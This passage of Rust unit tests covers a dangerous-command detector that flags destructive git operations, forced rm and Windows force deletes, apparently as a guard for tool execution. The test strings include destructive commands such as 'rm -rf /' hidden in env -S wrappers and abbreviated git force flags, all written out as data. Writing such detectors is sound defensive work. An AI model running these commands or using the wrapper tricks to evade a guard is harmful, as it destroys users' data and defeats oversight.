            "git push --force-with-lease --no-force-with-lease origin main",
            "git push -o force=true origin main",
            "git push -ofoo origin main",
            "git push -- --force",
            "git push origin +",
            "git push --force --help",
            // string literals / comments, not executed
            "echo 'git reset --hard'",
            "printf '%s' 'git push --force'",
        ] {
            assert_eq!(bash(s), None, "unexpected match for non-destructive git command: {s}");
        }
        assert_eq!(dangerous("git status; git push origin main", true, true), None);
    }

    #[test]
    fn always_ask_rules_take_precedence_over_destructive_git() {
        assert_eq!(bash("git reset --hard && rm -rf /tmp/x"), Some(Match::ForcedRm));
        assert_eq!(bash("git push --force; rm -rf /tmp/x; )"), Some(Match::ForcedRm));
        assert_eq!(bash("find . -exec git checkout -- {} \\; -exec rm -rf {} \\;"), Some(Match::ForcedRm));
        assert_eq!(
            dangerous("git reset --hard; Remove-Item build -Force", true, true),
            Some(Match::WindowsForceDelete)
        );
    }

    #[test]
    fn git_long_option_abbreviations_match_git_semantics() {
        for s in [
            // Dangerous abbreviated options
            "git reset --h",
            "git reset --ha",
            "git clean --f",
            "git clean --for",
            "git clean -n --no-dry-r -f",
            "git checkout --for main",
            "git restore --w file.txt",
            "git restore -S --wo file.txt",
            "git restore --st --no-st file.txt",
            "git push --force-w origin main",
            "git push --force-with=main:deadbeef origin main",
            "git push -n --no-dry-r --force origin main",
        ] {
            assert_eq!(bash(s), Some(Match::DestructiveGit), "expected DestructiveGit for abbreviated flag: {s}");
        }
        for s in [
            // Non-destructive abbreviated options & ambiguous prefixes
            "git reset --so HEAD~1",
            "git clean --dry-r -f",
            "git clean --f --no-f",
            "git clean --force --no-for",
            "git clean --ex -f -n",
            "git restore --st file.txt",
            "git restore --no-w file.txt",
            "git push --dry-r --force origin main",
            "git push --force-with-lease --no-force-w origin main",
            "git push --f origin main", // ambiguous across force/force-with-lease/force-if-includes/follow-tags
        ] {
            assert_eq!(bash(s), None, "unexpected match for safe/ambiguous abbreviated flag: {s}");
        }
    }

    /// Create an isolated temporary Git repository (clearing all inherited `GIT_*` env vars)
    /// containing committed + modified tracked files, a `feature` branch, an annotated `v1.0` tag,
    /// and a sibling non-repo directory `outside`.
    fn init_test_git_repo() -> (tempfile::TempDir, PathBuf, PathBuf) {
        let tmp = tempfile::tempdir().unwrap();
        let repo = tmp.path().join("repo");
        let sub = repo.join("sub");
        let outside = tmp.path().join("outside");
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::create_dir_all(&outside).unwrap();

        let git = |args: &[&str]| {
            let mut cmd = Command::new("git");
            for (key, _) in std::env::vars_os() {
                if key.to_string_lossy().starts_with("GIT_") {
                    cmd.env_remove(key);
                }
            }
            let status = cmd
                .current_dir(&repo)
                .args(args)
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status()
                .expect("git must be installed");
            assert!(status.success(), "git {args:?} failed");
        };

        git(&["init", "-q", "-b", "main"]);
        std::fs::write(repo.join("tracked.txt"), "v1\n").unwrap();
        std::fs::write(sub.join("nested.txt"), "v1\n").unwrap();
        std::fs::write(repo.join("main"), "file sharing branch name\n").unwrap();
        std::fs::write(outside.join("tracked.txt"), "not a git repo\n").unwrap();
        git(&["add", "tracked.txt", "sub/nested.txt", "main"]);
        git(&[
            "-c",
            "user.name=Test",
            "-c",
            "user.email=t@example.com",
            "-c",
            "commit.gpgsign=false",
            "commit",
            "-q",
            "-m",
            "init",
        ]);
        git(&["branch", "feature"]);
        git(&[
            "-c",
            "user.name=Test",
            "-c",
            "user.email=t@example.com",
            "-c",
            "tag.gpgsign=false",
            "tag",
            "-a",
            "v1.0",
            "-m",
            "release",
        ]);
        // Modify tracked files to simulate uncommitted work that checkout would discard.
        std::fs::write(repo.join("tracked.txt"), "uncommitted\n").unwrap();
        std::fs::write(sub.join("nested.txt"), "uncommitted\n").unwrap();

        (tmp, repo, outside)
    }

    #[test]
    fn single_operand_git_checkout_distinguishes_files_from_branches_in_repo() {
        let (_tmp, repo, outside) = init_test_git_repo();

        let in_repo =
            |cmd: &str| dangerous_with_options(cmd, false, Options { cwd: Some(&repo), ..Options::default() });

        // Single-operand worktree file restores must match DestructiveGit.
        for s in [
            "git checkout tracked.txt",
            "git checkout -q tracked.txt",
            "git checkout sub/nested.txt",
            "git -C sub checkout nested.txt",
            "git -Csub checkout nested.txt",
            "git checkout '*.txt'",
            "git checkout ':(top)tracked.txt'",
            "git checkout ':/tracked.txt'",
        ] {
            assert_eq!(in_repo(s), Some(Match::DestructiveGit), "expected DestructiveGit in repo for: {s}");
        }

        // Branch switches, tags, commits, merge-base syntax, ambiguous ref+file, and branch-mode flags must NOT match.
        for s in [
            "git checkout feature",
            "git checkout v1.0",
            "git checkout HEAD",
            "git checkout -",
            "git checkout main...feature",
            "git checkout main", // resolves as branch ref too (git rejects ambiguous checkout)
            "git checkout --detach tracked.txt",
            "git checkout -t tracked.txt",
            "git checkout --track tracked.txt",
            "git checkout nonexistent-branch",
        ] {
            assert_eq!(in_repo(s), None, "unexpected match in repo for branch/non-path checkout: {s}");
        }

        // Outside a git repository, single-operand checkout is not flagged.
        assert_eq!(
            dangerous_with_options(
                "git checkout tracked.txt",
                false,
                Options { cwd: Some(&outside), ..Options::default() }
            ),
            None
        );
    }

    #[test]
    fn disabled_rule_never_masks_other_enabled_rules_in_compound_command() {
        let mut no_rm = MatchSet::EMPTY;
        no_rm.insert(Match::ForcedRm);
        let mut no_git = MatchSet::EMPTY;
        no_git.insert(Match::DestructiveGit);
        let mut no_win = MatchSet::EMPTY;
        no_win.insert(Match::WindowsForceDelete);

        assert_eq!(
            dangerous_with_options(
                "rm -rf dist && git clean -fdx",
                false,
                Options { disabled: no_rm, ..Options::default() }
            ),
            Some(Match::DestructiveGit)
        );
        assert_eq!(
            dangerous_with_options(
                "find . -delete -exec git clean -fd \\;",
                false,
                Options { disabled: no_rm, ..Options::default() }
            ),
            Some(Match::DestructiveGit)
        );
        assert_eq!(
            dangerous_with_options(
                "git reset --hard && rm -rf dist",
                false,
                Options { disabled: no_git, ..Options::default() }
            ),
            Some(Match::ForcedRm)
        );
        assert_eq!(
            dangerous_with_options(
                "Remove-Item build -Force; git reset --hard",
                true,
                Options { windows: true, disabled: no_win, ..Options::default() }
            ),
            Some(Match::DestructiveGit)
        );
    }

    #[test]
    fn disabled_destructive_git_skips_external_git_queries() {
        let (_tmp, repo, _outside) = init_test_git_repo();

        let mut no_git = MatchSet::EMPTY;
        no_git.insert(Match::DestructiveGit);
        let disabled_opts = Options { windows: true, cwd: Some(&repo), disabled: no_git };

        GIT_REV_PARSE_QUERIES.with(|c| c.set(0));
        assert_eq!(dangerous_with_options("git checkout tracked.txt", false, disabled_opts), None);
        assert_eq!(
            dangerous_argv_with_options(&["git", "checkout", "tracked.txt"].map(str::to_string), disabled_opts),
            None
        );
        assert_eq!(dangerous_with_options("git checkout tracked.txt", true, disabled_opts), None);
        assert_eq!(
            dangerous_with_options("git checkout tracked.txt && rm -rf dist", false, disabled_opts),
            Some(Match::ForcedRm)
        );
        assert_eq!(
            GIT_REV_PARSE_QUERIES.with(std::cell::Cell::get),
            0,
            "disabled destructive_git must not spawn external git rev-parse queries"
        );

        // Sanity check: when enabled, the same command runs the query and detects DestructiveGit.
        assert_eq!(
            dangerous_with_options(
                "git checkout tracked.txt",
                false,
                Options { cwd: Some(&repo), ..Options::default() }
            ),
            Some(Match::DestructiveGit)
        );
        assert_eq!(GIT_REV_PARSE_QUERIES.with(std::cell::Cell::get), 1);
    }

    #[test]
    fn env_split_string_handles_bundled_short_flags_and_stops_at_operands() {
        for cmd in [
            "env -iS 'rm -rf /'",
            "env -vS'rm -rf /'",
            "nohup env -iS 'rm -rf /'",
            "env --s 'rm -rf /'",
            "env --split 'rm -rf /'",
            "env --sp='rm -rf /'",
            "nohup env --s 'rm -rf /'",
        ] {
            assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "{cmd}");
        }
        assert_eq!(env_split_string_payload(&["-uS".into(), "ls".into()]), None);
        assert_eq!(env_split_string_payload(&["FOO=1".into(), "ls".into(), "-S".into()]), None);
        assert_eq!(dangerous("env -uS ls", false, false), None);
        assert_eq!(dangerous("env FOO=1 ls -S", false, false), None);
        assert_eq!(dangerous("env --u FOO ls", false, false), None);
        assert_eq!(dangerous("env --u=FOO ls -S", false, false), None);
    }
}
